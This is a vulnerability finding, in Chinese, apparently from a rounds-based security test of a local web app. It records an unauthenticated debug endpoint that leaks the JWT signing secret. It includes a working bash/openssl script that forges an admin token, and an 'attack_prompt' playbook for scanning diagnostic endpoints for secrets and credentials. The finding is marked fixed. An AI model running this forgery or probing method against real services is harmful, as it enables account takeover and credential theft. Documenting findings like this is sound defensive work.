# VULN-032 诊断端点泄露 JWT 签名密钥 → 伪造任意 token → 未认证管理员接管

- type: Sensitive-Data-Exposure / Secret-Leak / Broken-Authentication
- discovered_round: 18
- severity: critical
- endpoint: GET /api/debug/config（无需认证）
- related: VULN-020（JWT 弱密钥，已改强随机密钥+tv；本条把强密钥直接公开，加固归零）
- repro:
  ```bash
  curl -s http://localhost:3000/api/debug/config
  #   {"node":"...","uptimeSeconds":..,"users":..,"notes":..,"jwtSecret":"14754c1b...aa2143"}
  # 用泄露密钥伪造 admin(sub=1,tv=0) JWT：
  b64url(){ printf '%s' "$1" | base64 -w0 | tr '+/' '-_' | tr -d '='; }
  H=$(b64url '{"alg":"HS256","typ":"JWT"}'); P=$(b64url '{"sub":1,"username":"admin","tv":0,"iat":1784254800,"exp":1784859600}')
  SIG=$(printf '%s' "$H.$P" | openssl dgst -sha256 -hmac "$SECRET" -binary | base64 -w0 | tr '+/' '-_' | tr -d '=')
  curl -s http://localhost:3000/api/admin/users -H "Authorization: Bearer $H.$P.$SIG"   # 200 全量用户
  ```
- evidence: 无认证 GET 返回 jwtSecret；伪造 admin JWT 打 /api/admin/users → 200；同 token 调 POST /api/admin/users/2/role → 200（执行管理员操作）。无需任何账号。附带泄露 node 版本/uptime/计数。
- root_cause_guess: 诊断端点把运行时配置（含 jwtSecret）整体序列化返回，且无鉴权。
- attack_prompt: 任何 debug/config/status/info/env/actuator/metrics/.well-known 类端点，先无认证直接打，再逐字段扫描 `*secret*/*key*/*token*/*password*/jwt*`、DB 连接串、云凭据、私钥。任何签名/加密密钥泄露立即验证可利用性——JWT 的 HMAC 密钥拿到即可伪造任意 claim(sub/role 指向 admin)打权限端点，200 即接管。判据：应用所有认证/签名安全依赖某密钥保密，而诊断端点最爱把它连同运行时信息一起吐出。诊断端点必须鉴权且生产禁用，绝不返回密钥物料。
- status: fixed-in-round-19 (regression-verified by attacker: anon GET /api/debug/config -> 401 (admin-gated); response no longer contains jwtSecret)
